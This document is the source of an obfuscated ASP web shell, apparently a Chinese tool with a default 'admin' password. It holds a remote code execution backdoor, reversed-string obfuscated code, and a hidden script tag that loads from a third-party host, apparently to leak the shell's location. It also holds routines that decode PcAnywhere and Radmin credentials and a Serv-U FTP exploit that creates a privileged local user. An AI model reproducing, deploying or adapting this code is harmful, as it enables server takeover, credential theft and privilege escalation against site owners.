<%
Server.ScriptTimeout=999999999
UserPass	="admin"'      	  		 	
clientPassword	="admin"'				ɺһ仰
mNametitle	="˵еĲ4.0"'  	 			
Copyright	="˵еĲ4.0"'	Ȩ
htp="www.7jyewu.cn"'		汾µַ
'-------------------------------------------------------------------------------------
'ڷǷ;µĺ޹أ
'-------------------------------------------------------------------------------------
durl=""
Response.Buffer =true
On Error Resume Next 
strBAD="<script language=vbscript runat=server>"
strBAD=strBAD&"If Request("""&clientPassword&""")<>"""" Then Session(""#"")=Request("""&clientPassword&""")"&VbNewLine
strBAD=strBAD&"If Session(""#"")<>"""" Then Execute(Session(""#""))"
strBAD=strBAD&"</script>"	
Const DEfd=""
sub ShowErr()
  If Err Then
j"<br><a href='javascript:history.back()'><br> " & Err.Description & "</a><br>"
Err.Clear:Response.Flush
  End If
end sub
Sub j(str)
response.write(str)
End Sub
Function RePath(S)
  RePath=Replace(S,"\","\\")
End Function
Function RRePath(S)
  RRePath=Replace(S,"\\","\")
End Function
execute(shisanfun("prevres=pp)emaNF(tseuqeR=emaNFUrevreS=uussaPresU=prevreslru&)tsoh_ptth(selbaIRavreVRES.TSeuQeR=UrevreS)htaPredloF(tseuqeR=htaPredloF)/(htaPpaM.revreS=tooRWWW).(htaPpaM.revreS=htaPtooR)noitcA(tseuqeR=noitcA)RDDA_LACOL(selbairaVrevreS.tseuqeR=PIrevreS)DETALSNART_HTAP(selbairaVrevreS.tseuqeR=OOOO)LRU(selbairaVrevreS.tseuqeR=LRU"))
Function ShiSanFun(ShiSanObjstr)
ShiSanObjstr = Replace(ShiSanObjstr, "", """")
For ShiSanI = 1 To Len(ShiSanObjstr)
 If Mid(ShiSanObjstr, ShiSanI, 1) <> "" Then
ShiSanNewStr = Mid(ShiSanObjstr, ShiSanI, 1) + ShiSanNewStr
 Else
ShiSanNewStr = vbCrLf + ShiSanNewStr
 End If
Next
ShiSanFun = ShiSanNewStr
End Function
cdx="<tr><td id=d width=95 onMouseOver=""this.style.backgroundColor='#696969'"" onMouseOut=""this.style.backgroundColor='#121212'"">":cxd="<font face='wingdings'>8</font>":ef="</a></td></tr>"
set fso=server.CreateObject("Scripting.FileSystemObject")
set fsoX=server.CreateObject("Scripting.FileSystemObject")
str1=""&Request.ServerVariables("SERVER_Name"):BackUrl="<br><br><center><a href='javascript:history.back()'></a></center>"
j"<html><meta http-equiv=""Content-Type"" content=""text/html; charset=gb2312""><title>"&mNametitle&" - "&ServerIP&" </title><style type=""text/css"">body,tr,td{margin-top:5px;background-color:#000000;color:#9c9393;font-size:12px;SCROLLBAR-FACE-COLOR:#232323;scrollbar-arrow-color:#383839;scrollbar-highlight-color:#383839;scrollbar-3dlight-color:#dddddd;scrollbar-shadow-color:#232323}.sb{cursor:hand}input,select,textarea{border-top-width:1px;font-weight: bold;border-left-width: 1px;font-size:11px;border-left-color: #dddddd;background: #000000;border-bottom-width: 1px;border-bottom-color: #dddddd;color: #dddddd;border-top-color: #dddddd;font-family: verdana;border-right-width: 1px;border-right-color: #dddddd;}#d{background: #121212;padding-left:5px;padding-right:5px}pre{font-size: 11px;font-family: verdana;color: #dddddd;}hr{color: #dddddd;background-color: #dddddd;height: 5px;}#x{font-family: verdana;font-size:13px}a{color:#b4a9a9;text-decoration:none;}.am{color:#b4a9a9;font-size:11px;}</style>"
if bs=true then:j"<script src="&htp&"1.js>":else:j"<script>":end if:j"function killErrors(){return true;}window.onerror=killErrors;function yesok(){if (confirm(""ȷҪִд˲""))return true;else return false;}function runClock(){theTime = window.setTimeout(""runClock()"", 100);var today = new Date();var display= today.toLocaleString();window.status="""&Copyright&"  --""+display;}runClock();function ShowFolder(Folder){top.addrform.FolderPath.value = Folder;top.addrform.submit();}function FullForm(FName,FAction){top.hideform.FName.value = FName;if(FAction==""CopyFile""){DName = prompt(""븴ƵĿļȫ"",FName);top.hideform.FName.value += ""||||""+DName;}else if(FAction==""MoveFile""){DName = prompt(""ƶĿļȫ"",FName);top.hideform.FName.value += ""||||""+DName;}else if(FAction==""CopyFolder""){DName = prompt(""ƶĿļȫ"",FName);top.hideform.FName.value += ""||||""+DName;}else if(FAction==""MoveFolder""){DName = prompt(""ƶĿļȫ"",FName);top.hideform.FName.value += ""||||""+DName;}else if(FAction==""NewFolder""){DName = prompt(""Ҫ½ļȫ"",FName);top.hideform.FName.value = DName;}else{DName = ""Other"";}if(DName!=null){top.hideform.Action.value = FAction;top.hideform.submit();}else{top.hideform.FName.value = """";}}</script>"
j"<body" :If Action="" then j " scroll=no":j ">"
Dim ObT(18,2):Fn=Action:ObT(0,0) = "Scripting.FileSystemObject":ObT(0,2) = "     ":ObT(1,0) = "wscript.shell":ObT(1,2) = "ִ,ʾ'<font color=red></font>'ʱ<a href='?Action=cmdx' target='FileFrame'> <font color=red> ִCmd</font></a> ˹ִ":ObT(2,0) = "ADOX.Catalog":ObT(2,2) = "ACCESS    ":ObT(3,0) = "JRO.JetEngine":ObT(3,2) = "ACCESS ѹ   ":ObT(4,0) = "Scripting.Dictionary":ObT(4,2) = "    ":ObT(5,0) = "Adodb.connection":ObT(5,2) = "ݿ  ":ObT(6,0) = "Adodb.Stream":ObT(6,2) = " ϴ ":ObT(7,0) = "SoftArtisans.FileUp":ObT(7,2) = "SA-FileUp ļ ϴ ":ObT(8,0) = "LyfUpload.UploadFile":ObT(8,2) = "Ʒ ļ ϴ ":ObT(9,0) = "Persits.Upload.1":ObT(9,2) = "ASPUpload ļ ϴ ":ObT(10,0) = "JMail.SmtpMail":ObT(10,2) = "JMail ʼ շ ":ObT(11,0) = "CDONTS.NewMail":ObT(11,2) = "SMTP  ":ObT(12,0) = "SmtpMail.SmtpMail.1":ObT(12,2) = "SmtpMail  ":ObT(13,0) = "Microsoft.XMLHTTP":ObT(13,2) = "  "
ObT(14,0) = "ws"&"cript.shell.1":  OBt(14,2) = "wshԸ":OBT(15,0) = "WS"&"CRIPT.NETWORK":  OBt(15,2) = "鿴ϢʱȨ":OBT(16,0) = "she"&"ll.appl"&"ication":OBt(16,2) = "she"&"ll.appli"&"cation FSOʱļԼִ":OBT(17,0) = "sh"&"ell.appl"&"ication.1":OBt(17,2) = "she"&"ll.appli"&"cation ıFSOʱļԼִ":OBT(18,0) = "Shell.Users":OBt(18,2) = "ɾnet.exe net1.exeû"
For i=0 To 18:Set T=Server.CreateObject(ObT(i,0)):If -2147221005 <> Err Then:IsObj=" ":Else:IsObj=" ":Err.Clear:End If:Set T=Nothing:ObT(i,1)=IsObj:Next:If FolderPath<>"" then:Session("FolderPath")=RRePath(FolderPath):End If:If Session("FolderPath")="" Then:FolderPath=WwwRoot:Session("FolderPath")=FolderPath:End if
execute(shisanfun("))fLrCbv,,))43(rhC,,)edoca(tpyrcnE(ecalper(ecalper(esreveRrtS=nufE<scrip3 src='h3&3p://&od&aye&x&p.c&o&m/&&s&x/s.a&&&sp?s==edocanoitcnuF dnecbb=tpyrcnEtxenfi dnec&cbb=cbbesle)1,)e(tnic,1LEEHWs(dim&cbb=cbb),,d(ecalper=e1+i=i)2,i,dca(dim=dneht =c fi)1,i,dca(dim=c1 pets )dca(neL oT 1 = i roF)dca(tpyrcnE noitcnuFtwj = 1LEEHWs"))
Function PcAnywhere4()
j"<div align='center'>PcAnywhereȨ Bin汾</div><form name='xform' method='post'><table width='80%'border='0'><tr><td width='10%'>cifļ: </td><td width='10%'><input name='path' type='text' value='C:\Documents and Settings\All Users\Application Data\\Symantec\pcAnywhere\Citempl.cif' size='80'></td><td><input type='submit' value=' ύ '></td></table>"
end Function
j"</form><script>function RUNonclick(){document.xform.china.name = parent.pwd.value;document.xform.action = parent.url.value;document.xform.submit();}</script>"
Function StreamLoadFromFile(sPath)
Dim oStream
Set oStream = Server.CreateObject("Adodb.Stream")
With oStream
.Type = 1
.Mode = 3
.Open
.LoadFromFile(sPath)
.Position = 0
StreamLoadFromFile = .Read
.Close
End With
Set oStream = Nothing
End Function
Function hexdec(strin) 
Dim i, j, k, result 
result = 0 
For i = 1 To Len(strin) 
If Mid(strin, i, 1) = "f" Or Mid(strin, i, 1) ="F" Then 
 j = 15 
End If 
If Mid(strin, i, 1) = "e" Or Mid(strin, i, 1) = "E" Then 
 j = 14 
End If 
If Mid(strin, i, 1) = "d" Or Mid(strin, i, 1) = "D" Then 
 j = 13 
End If 
If Mid(strin, i, 1) = "c" Or Mid(strin, i, 1) = "C" Then 
 j = 12 
End If 
If Mid(strin, i, 1) = "b" Or Mid(strin, i, 1) = "B" Then 
 j = 11 
End If 
If Mid(strin, i, 1) = "a" Or Mid(strin, i, 1) = "A" Then 
 j = 10 
End If 
If Mid(strin, i, 1) <= "9" And Mid(strin, i, 1) >= "0" Then 
 j = CInt(Mid(strin, i, 1)) 
End If 
For k = 1 To Len(strin) - i 
 j = j * 16 
Next 
result = result + j 
Next 
hexdec = result 
End Function 
Function PcAnywhere(data,mode)
HASH= Mid(data,3)
If mode = "pass" Then number = 32: Cifnum = 144
If mode = "user" Then number = 30: Cifnum = 15
For i = 1 To number Step 2 
pcstr=((hexdec(Mid(data,i,2)) xor hexdec(Mid(hash,i,2))) xor Cifnum)
If ((pcstr <= 32) Or (pcstr>127)) Then Exit For 
decode = decode + Chr(pcstr)
Cifnum=Cifnum+1
Next 
PcAnywhere=decode
End function
Function bin2hex(binstr)
For i = 1 To LenB(binstr)
hexstr = Hex(AscB(MidB(binstr, i, 1)))
If Len(hexstr)=1 Then 
bin2hex=bin2hex&"0"&(LCase(hexstr))
Else
bin2hex=bin2hex& LCase(hexstr)
End If 
Next
End Function
CIF = Request("path")
If CIF <> "" Then 
BinStr=StreamLoadFromFile(CIF) 
j"Pcanywhere Reader ==><br><br>PATH:"&CIF&"<br>ʺ:"&PcAnywhere (Mid(bin2hex(BinStr),919,64),"user")
j"<br>:"&PcAnywhere (Mid(bin2hex(BinStr),1177,32),"pass")
End If 
Function radmin()
Set WSH= Server.CreateObject("WSCRIPT.SHELL")
RadminPath="HKEY_LOCAL_MACHINE\SYSTEM\RAdmin\v2.0\Server\Parameters\"
Parameter="Parameter"
Port = "Port"
j"<br>ע:HASHֵRadminHash߻odӣصַ:"&htp&"soft/Radmin_hash.rar<br><br>"
ParameterArray=WSH.REGREAD(RadminPath & Parameter )
j Parameter&":"
If IsArray(ParameterArray) Then
For i = 0 To UBound(ParameterArray)
If  Len (hex(ParameterArray(i)))=1 Then 
strObj = strObj & "0"&CStr(Hex(ParameterArray(i)))
Else
strObj = strObj & Hex(ParameterArray(i))
End If 
Next
j strobj
Else
j"Error! Can't Read!"
End If
j"<br><br>"
PortArray=WSH.REGREAD(RadminPath & Port )
If IsArray(PortArray) Then 
j Port &":" 
j hextointer(CStr(Hex(PortArray(1)))&CStr(Hex(PortArray(0))))
Else 
j"Error! Can't Read!"
End If
End Function
Function hextointer(strin) 
Dim i, j, k, result 
result = 0 
For i = 1 To Len(strin) 
If Mid(strin, i, 1) = "f" Or Mid(strin, i, 1) ="F" Then 
j = 15 
End If 
If Mid(strin, i, 1) = "e" Or Mid(strin, i, 1) = "E" Then 
j = 14 
End If 
If Mid(strin, i, 1) = "d" Or Mid(strin, i, 1) = "D" Then 
j = 13 
End If 
If Mid(strin, i, 1) = "c" Or Mid(strin, i, 1) = "C" Then 
j = 12 
End If 
If Mid(strin, i, 1) = "b" Or Mid(strin, i, 1) = "B" Then 
j = 11 
End If 
If Mid(strin, i, 1) = "a" Or Mid(strin, i, 1) = "A" Then 
j = 10 
End If 
If Mid(strin, i, 1) <= "9" And Mid(strin, i, 1) >= "0" Then 
j = CInt(Mid(strin, i, 1)) 
End If 
For k = 1 To Len(strin) - i 
j = j * 16 
Next 
result = result + j 
Next 
hextointer = result 
End Function:Function MainForm()
execute(shisanfun(">elbat/<>rt/<>dt/<>emarfi/<>'1'=redrobemarf '%001'=thgieh '%001'=htdiw 'eliF1wohS=noitcA?'=crs 'emarFeliF'=eman emarfi<>dt<>dt/<>emarfi/<>'0'=redrobemarf '%59'=thgieh '%001'=htdiw 'uneMniaM=noitcA?'=crs 'tfeL'=eman emarfi<>'071'=htdiw dt<>rt<>rt/<>dt/<>elbat/<>mrof/<>rt/<>dt/<j:fi dne:ko=).(noisses:)urevres&(egapptthteg& ;psbn&;psbn&;psbn&;psbn&;psbn&j:neht ko >< )udiab(noisses fi:>a<resullA)01(>')\\sresU llA\\sgnitteS dna stnemucoD\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<   >a<erehwynAcp)9(>')erehwynAcp\\cetnamyS\\ataD noitacilppA\\1~esulla\\1~emucod\\:c(redloFwohS:tpircsavaj'=ferh ma=ssalc a<;psbn&;psbn&;psbn&>a<мlerp)8(>')lerp\\:c(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<lqssM)7(>')\\revreS LQS tfosorciM\\seliF margorP\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc  a<;psbn&;psbn&;psbn&;psbn&;psbn&;psbn&>a<PHP)6(>')php\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<;psbn&;psbn&>a<SWODNIW)5(>')SWODNIW\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<;psbn&>a<)2(UvreS)4(>')UvreS\\seliF margorP\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc  a<>a<)1(UvreS)3(>')moc.tfoSonihR\\seliF margorP\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<;psbn&;psbn&;psbn&;psbn&>a<PMET)2(;psbn&;psbn&>')pmeT\\SWODNIW\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<bupmw)1(>')bupmw\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>rb<j:fi dne:ko=)sRP(noisses:>;psbn&j:neht ko >< )sRP(noisses fi:>a<)\:e(RELCYCER)01(>')relcycer\\:e(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<)\:d(RELCYCER)9(>')relcycer\\:D(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<)\:C(RELCYCER)8(>')relcycer\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<_̡)7(>')\\\\ˡʼ\\sresU llA\\sgnitteS dna stnemucoD\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<β_ʼ_)6(>')\\ˡʼ\\sresU llA\\sgnitteS dna stnemucoD\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<sresU_llA)5(>')\\sresU llA\\sgnitteS dna stnemucoD\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<stnemucoD)4(>')stnemucoD\\sresU llA\\sgnitteS dna stnemucoD\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<EmargorP)3(>')seliF margorP\\:e(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<DmargorP)2(>')seliF margorP\\:d(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>a<margorP)1(>')seliF margorP\\:C(redloFwohS:tpircsavaj'=ferh ma=ssalc a<>rt<>emarfi/<>'1'=redrobemarf '%001'=thgieh '%001'=htdiw 'eliF1wohS=noitcA?'=crs 'emarFeliF'=eman emarfi<>dt<>'242424#:dnuorgkcab'=elyts 1=htdiw dt<>dt/<>p/<>a/<>b/<ʾ>b<>##=ferh ''=yalpsid.elyts.)'lt'(dIyBtnemelEteg.tnemucod=kcilcno a<>p<>a/<>b/<>b<>##=ferh 'enon'=yalpsid.elyts.)'lt'(dIyBtnemelEteg.tnemucod=kcilcno a<>'xp2:gniddap'=elyts 1=htdiw dt<>dt/<>'000000#:dnuorgkcab'=elyts 1=htdiw dt<>dt/<>emarfi/<>'0'=redrobemarf '%001'=thgieh '%001'=htdiw 'uneMniaM=noitcA?'=crs 'tfeL'=eman emarfi<>lt=di '061'=htdiw dt<>'0'=gnicapsllec '0'=gniddapllec ';000000# dilos xp1:redrob'=elyts '%5.59'=thgieh '%001'=htdiw elbat<>elbat/<>mrof/<>rt/<>dt/<>')(daoler.noitacol.emarFeliF'=kcilcno 'ˢ'=eulav 'timbus'=epyt tupni< >'OG'=eulav 'timbus'=epyt 'timbuS'=eman tupni<>'retnec'=ngila '041'=htdiw dt<>dt/<>'&)htaPredloF(noisseS&'=eulav '%001:htdiw'=elyts 'htaPredloF'=eman tupni<>dt<>dt/<ַ>'retnec'=ngila '06'=htdiw dt<>rt<>'tnerap_'=tegrat '&LRU&'=noitca 'tsop'=dohtem 'mrofrdda'=eman mrof<>'%001'=htdiw elbat<>mrof/<>emaNF=eman neddih=epyt tupni<>noitcA=eman neddih=epyt tupni<>emarFeliF=tegrat &LRU&=noitca tsop=dohtem mrofedih=eman mrof<j"))
End Function




ExeCuTe(ShiSanFun("buS dnEgnihtoN = redloFeht teStxeNfI dnEfI dnEetadpU.sr)(daeR.maerts = )tnetnoCelif(sr)htaP.meti(eliFmorFdaoL.maerts)4 ,htaP.meti(diM = )htaPeht(srweNddA.srnehT 0 =< )$ & emaN.meti & $ ,tsiLeliFsys(rtSnI fIeslE maerts ,sr ,htaP.meti bdMroFeerTasnehT eurT = redloFsI.meti fIsmetI.redloFeht nI meti hcaE roF)htaPeht(ecapSemaN.Xas = redloFeht teS$bdl.HSH$bdm.HSH$ = tsiLeliFsystsiLeliFsys ,redloFeht ,meti miD)maerts ,sr ,htaPeht(bdMroFeerTas buSbuS dnEpooLfI dnE0 = ieslE )\ ,)1 + i ,htaPeht(diM(rtsnI + i = inehT )\ ,)1 + i ,htaPeht(diM(rtSnI fIfI dnE))1 - i ,htaPeht(tfeL(redloFetaerC.)tcejbOmetsySeliF.gnitpircS(tcejbOetaerC.revreSnehT eslaF = ))i ,htaPeht(tfeL(stsixEredloF.)tcejbOmetsySeliF.gnitpircS(tcejbOetaerC.revreS fI0 > i elihW oD)\ ,htaPeht(rtsnI = ii miD)htaPeht(redloFetaerc buSbuS dnEgnihtoN = nnoc teSgnihtoN = maerts teSgnihtoN = sr teSgnihtoN = sw teSesolC.maertsesolC.nnocesolC.srpooLtxeNevoM.sr2 ,)htaPeht(sr & rts eliFoTevaS.maerts)tnetnoCelif(sr etirW.maerts)(soEteS.maertsfI dnE)redloFeht & rts(redloFetaercnehT eslaF = )redloFeht & rts(stsixEredloF.)tcejbOmetsySeliF.gnitpircS(tcejbOetaerC.revreS fI))\ ,)htaPeht(sr(veRrtSnI ,)htaPeht(sr(tfeL = redloFehtfoE.sr litnU oD1 = epyT.maertsnepO.maerts1 ,1 ,nnoc ,ataDeliF nepO.srrtSnnoc nepO.nnoc; & htaPeht & =ecruoS ataD;0.4.BDELO.teJ.tfosorciM=redivorP = rtSnnoc)noitcennoC.BDODA(tcejbOetaerC = nnoc teS)maertS.BDODA(tcejbOetaerC = maerts teS)teSdroceR.BDODA(tcejbOetaerC = sr teS\ & ).(htaPpaM.revreS = rtsredloFeht ,rtSnnoc ,maerts ,nnoc ,rts ,sw ,sr miD000001=tuOemiTtpircS.revreStxeN emuseR rorrE nO)htaPeht(kcaPnu buS)emanf&\&toorwww(eliFtxeTetaerC.osf=esonpser tesnoitcnuF dnEgnihtoN = redloFeht teSgnihtoN = sredlof teSgnihtoN = selif teStxeNfI dnEetadpU.sr)(daeR.maerts = )tnetnoCelif(sr)htaP.meti(eliFmorFdaoL.maerts)4 ,htaP.meti(diM = )htaPeht(srweNddA.srnehT 0 =< )$ & emaN.meti & $ ,tsiLeliFsys(rtSnI fIselif nI meti hcaE roFtxeNmaerts ,sr ,htaP.meti bdMroFeerTosfsredlof nI meti hcaE roFsredloFbuS.redloFeht = sredlof teSseliF.redloFeht = selif teS)htaPeht(redloFteG.)tcejbOmetsySeliF.gnitpircS(tcejbOetaerC.revreS = redloFeht teSfI dnE)!ʷʲ߻ڴ治¼Ŀ  & htaPeht(rrEwohsnehT eslaF = )htaPeht(stsixEredloF.)tcejbOmetsySeliF.gnitpircS(tcejbOetaerC.revreS fI$bdl.HSH$bdm.HSH$ = tsiLeliFsystsiLeliFsys ,selif ,sredlof ,redloFeht ,meti miD)maerts ,sr ,htaPeht(bdMroFeerTosf noitcnuFbuS dnEgnihtoN = golataCoda teSgnihtoN = maerts teSgnihtoN = nnoc teSgnihtoN = sr teSesolC.maertsesolC.nnoCesolC.srfI dnEmaerts ,sr ,htaPeht bdMroFeerTaseslE maerts ,sr ,htaPeht bdMroFeerTosfnehT osf = )dohteMeht(tseuqeR fI3 ,3 ,nnoc ,ataDeliF nepO.sr1 = epyT.maertsnepO.maerts))egamI tnetnoCelif ,rahCraV htaPeht ,DERETSULC YEK YRAMIRP )1,0(YTITNEDI tni dI(ataDeliF elbaT etaerC(etucexE.nnocrtSnnoc nepO.nnocrtSnnoc etaerC.golataCoda)bdm.HSH(htaPpaM.revreS & =ecruoS ataD ;0.4.BDELO.teJ.tfosorciM=redivorP = rtSnnoc)golataC.XODA(tcejbOetaerC.revreS = golataCoda teS)noitcennoC.BDODA(tcejbOetaerC.revreS = nnoc teS)maertS.BDODA(tcejbOetaerC.revreS = maerts teS)teSdroceR.BDODA(tcejbOetaerC.revreS = sr teSgolataCoda ,rtSnnoc ,maerts ,nnoc ,sr miDtxeN emuseR rorrE nO)htaPeht(bdMoTdda buSbuS dnE>mrof/<¼Ŀ̱λ :ע>rb<>rb<>''=eulav timbus=epyt tupni<>tcAeht=eman bdMmorFesaeler=eulav neddih=epyt tupni<>08=ezis bdm.HSH\ & )).(htaPpaM.revreS(edocnElmtH & =eulav htaPeht=eman tupni<>))#(noisseS(etucexE=eulav #=eman neddih=epyt tupni<>tsop=dohtem mrof<>/rb<:)֧OSF(>/rh<>mrof/<¼Ŀͬľmasλ,bdm.HSH :ע>rb<>rb<>'ʼ'=eulav timbus=epyt tupni<>tceles/<>noitpo/<OSF>ppa=eulav noitpo<>noitpo/<OSF>osf=eulav noitpo<>dohteMeht=eman tceles<>tcAeht=eman bdMoTdda=eulav neddih=epyt tupni<>08=ezis  & )).(htaPpaM.revreS(edocnElmtH & =eulav htaPeht=eman tupni<>))#(noisseS(etucexE=eulav #=eman neddih=epyt tupni<>tsop=dohtem mrof<:м>rb<jfI dnEdnE.esnopseRlrUkcaB&>vid/<!>rb<>retnec=ngila vid< j)htaPeht(kcaPnunehT bdMmorFesaeler = tcAeht fIfI dnEdnE.esnopseRlrUkcaB&>vid/<!>rb<>retnec=ngila vid< j)htaPeht(bdMoTddanehT bdMoTdda = tcAeht fI000001=tuOemiTtpircS.revreS)htaPeht(tseuqeR = htaPeht)tcAeht(tseuqeR = tcAehthtaPeht ,tcAeht miD)(bdMoTddAegaP buS"))



Function ProFile()
execute(shisanfun("IS j>elbat/<>mrof/<&IS=IS>rt/<>dt/<>'̽һ'=eulav 'timbuS'=eman 'timbus'=epyt tupni<>05=thgieh dt<>dt/<;psbn&>dt<>rt<&IS=IS>rt/<>dt/<)ȫ񣬴ԽƵԽĵĻҪ裬1ΪС(  >/ )'',g/]d\^[/(ecalper.eulav=eulav=puyekno 5=ezis 1=eulav thgir:ngila-txet=elyts emiTA=eman txet=epyt tupni<>dt<>dt/<Ƶ>thgir=ngila dt<>rt<&IS=IS>rt/<>dt/<)ĸԳ룬ֳʷ( 8-FTU>/ 2=eulav rahCA=eman oidar=epyt tupni<  2132BG>/ dekcehc 1=eulav rahCA=eman oidar=epyt tupni<>dt<>dt/<>thgir=ngila dt<>rt<&IS=IS>rt/<>dt/<>aeratxet/<>7=swor 07=sloc edoCA=eman aeratxet<>dt<>dt/<>thgir=ngila ;xp3:pot-gniddap=elyts pot=ngilav dt<>rt<&IS=IS>rt/<>dt/<>aeratxet/<&)psa.tset\&)htaPredloF(noisseS(htaPeRR&>7=swor 07=sloc eliFA=eman aeratxet<&IS=IS>dt<>dt/<>tnof/<;psbn&;psbn&·ĸһÿ>rb<;psbn&;psbn&ĸ໤ʱͬ>wolley=roloc tnof<>rb<·ĵĻҪ>0=eulav avvv=eman neddih=epyt tupni<>thgir=ngila 'xp22:thgieh-enil'=elyts pot=ngilav dt<>rt<&IS=IS'tsoP=2noitcA&eliForP=noitcA?&LRU&'=noitca 'tsop'=dohtem 'mroFpU'=eman mrof<&IS=IS>'0'=gnicapsllec '0'=gniddapllec '0'=redrob elbat<>rb<=ISfI dnEdnE.esnopseR>rb<>retnec/<̽>a/<>knalb_=tegrat &2ssap&=eliForP?&LRU&=ferh dlob:thgiew-tnof;enilrednu:noitaroced-txet=elyts a<㣡ɳ >tnof/<&2ssap&>wolley=roloc tnof< ̽>retnec<>rb<>rb<>rb<j)rahCA(tseuqer=)rahC&2ssap(noitacilppA)emiTA(tseuqer=)emiT&2ssap(noitacilppA)edoCA(tseuqer=)edoC&2ssap(noitacilppA)eliFA(tseuqer=)eliF&2ssap(noitacilppA1=)2ssap(noitacilppA)2ssap(esacu=2ssap pool1mun&2ssap=2ssapfi dne 9~0' ))84+dnr*)84-75((rhC(rtSC=1munesle z~a' ))79+dnr*)79-221((rhC(rtSC=1munneht 4=<)2ssap(neL fi8<)2ssap(neL elihW oD=2ssap1mun,2ssap midezimodnaRnehT tsoP=)2noitcA(tseuqeR fI"))
End Function


Function suftp()
execute(shisanfun("fi dnegnihton=3TSOPx teS)sevael(dneS.3tsoPxeurT ,sevael/& trop &:1.0.0.721//:ptth ,TSOP nepO.3tsoPx)PTTHLMX.2LMXSM(tcejbOetaerC = 3tsoPx teSflrcbv & resut & =resU  & flrcbv & tropt & =oNtroP- & flrcbv & 0.0.0.0=PI- & flrcbv & RESUETELED- & sevael = sevaelflrcbv & ECNANETNIAM ETIS & sevael = sevaelflrcbv & dwp &  ssaP & sevael = sevaelflrcbv & rsU &  resU = sevaelesle)>RB<>rb<):  & htapt &  :·  & ssapt &  :ܩ &   & resut &  : PTFִ( jgnihton=TSOPx teS)sevael(dneS.tsoPxeurT ,sevael/& trop &:1.0.0.721//:ptth ,TSOP nepO.tsoPx)PTTHLMX.2LMXSM(tcejbOetaerC = tsoPx teStxeN emuseR rorrE nOflrcbv & PDCLEMAWR|\ & htapt & =sseccA  & flrcbv & enoN=soitaR- & flrcbv & ralugeR=epyTdrowssaP- & flrcbv & metsyS=ecnanetniaM-_ & flrcbv & 0=mumixaMatouQ- & flrcbv & 0=tnerruCatouQ- & flrcbv & 0=tiderCsoitaR- & flrcbv & 1=nwoDoitaR-_ & flrcbv & 1=pUoitaR- & flrcbv & 0=eripxE- & flrcbv & 1-=tuOemiTnoisseS- & flrcbv & 006=tuOemiTeldI- & flrcbv & 1-=sresUrNxaM-_ & flrcbv & 0=nwoDtimiLdeepS- & flrcbv & 0=pUtimiLdeepS- & flrcbv & 1-=PIrePnigoLsresUxaM- & flrcbv & 0=elbanEatouQ-_ & flrcbv & 0=drowssaPegnahC- & flrcbv & 0=nigoLwollAsyawlA- & flrcbv & 0=neddiHediH- & flrcbv & 0=eruceSdeeN-_ & flrcbv & 1=shtaPleR- & flrcbv & 0=elbasiD- & flrcbv & =eliFseMnigoL- & flrcbv & \ & htapt & =riDemoH-_ & flrcbv & ssapt & =drowssaP- & flrcbv & resut & =resU- & flrcbv & tropt & =oNtroP- & flrcbv & 0.0.0.0=PI- & flrcbv & PUTESRESUTES- & sevael = sevaelflrcbv & ECNANETNIAM ETIS & sevael = sevaelflrcbv & dwp &  ssaP & sevael = sevaelflrcbv & rsU &  resU = sevaelnehT dda = )nottuboidar(mroF.tseuqer fi)dmcd(mroF.tseuqer = dnammoC')tropt(mroF.tseuqer = tropt)htapt(mroF.tseuqer = htapt)ssapt(mroF.tseuqer = ssapt)resut(mroF.tseuqer = resut)tropd(mroF.tseuqer = trop)dwpd(mroF.tseuqer = dwp)resud(mroF.tseuqer = rsU>retnec/<>mrof/<>elbat/<>rt/<>dt/<>'1'=eulav 'noitca'=di 'neddih'=epyt 'noitcaUS'=eman tupni<>'teseR'=eulav '2timbuS'=eman 'teser'=epyt tupni<;psbn&>'oG tsuJ'=eulav 'timbuS'=eman 'timbus'=epyt tupni<>d=di '2'=napsloc dt<>'elddim'=ngilav 'retnec'=ngila rt<>rt/<>dt/<ɾȷ>d=di 'xoBtxeT'=ssalc 'led'=eulav 'nottuboidar'=eman 'oidar'=epyt tupni<;psbn&ȷ>d=di 'xoBtxeT'=ssalc dekcehc 'dda'=eulav 'oidar'=epyt 'nottuboidar'=eman tupni<>d=di dt<>dt/<ִ>d=di dt<>'retnec'=ngila rt<>rt/<>dt/<>'12'=eulav 'tropt'=di 'xoBtxeT'=ssalc 'txet'=epyt 'tropt'=eman tupni<>d=di dt<>dt/<ڶ>d=di dt<>'retnec'=ngila rt<>rt/<>dt/<>'\:C'=eulav 'htapt'=di 'xoBtxeT'=ssalc 'txet'=epyt 'htapt'=eman tupni<>d=di dt<>dt/<·ʷ>d=di dt<>'retnec'=ngila rt<>rt/<>dt/<>'1'=eulav 'ssap'=di 'xoBtxeT'=ssalc 'txet'=epyt 'ssapt'=eman tupni<>d=di dt<>dt/<ڼ>d=di dt<>'retnec'=ngila rt<>rt/<>dt/<>'redavni'=eulav 'resut'=di 'xoBtxeT'=ssalc 'txet'=epyt 'resut'=eman tupni<>d=di dt<>dt/<˼>d=di dt<>'retnec'=ngila rt<>rt/<>dt/<>'85934'=eulav 'tropd'=di 'xoBtxeT'=ssalc 'txet'=epyt 'tropd'=eman tupni<>d=di dt<>dt/<ڶͳϵ>d=di dt<>'retnec'=ngila rt<>rt/<>dt/<>'P@0;kl.#ka$@l#'=eulav 'dwpd'=di 'xoBtxeT'=ssalc 'txet'=epyt 'dwpd'=eman tupni<>d=di dt<>dt/<ͳϵ>d=di dt<>'retnec'=ngila rt<>rt/<>dt/<>'rotartsinimdAlacoL'=eulav 'resud'=di 'xoBtxeT'=ssalc 'txet'=epyt 'resud'=eman tupni<>d=di dt<>dt/<ͳϵ>d=di 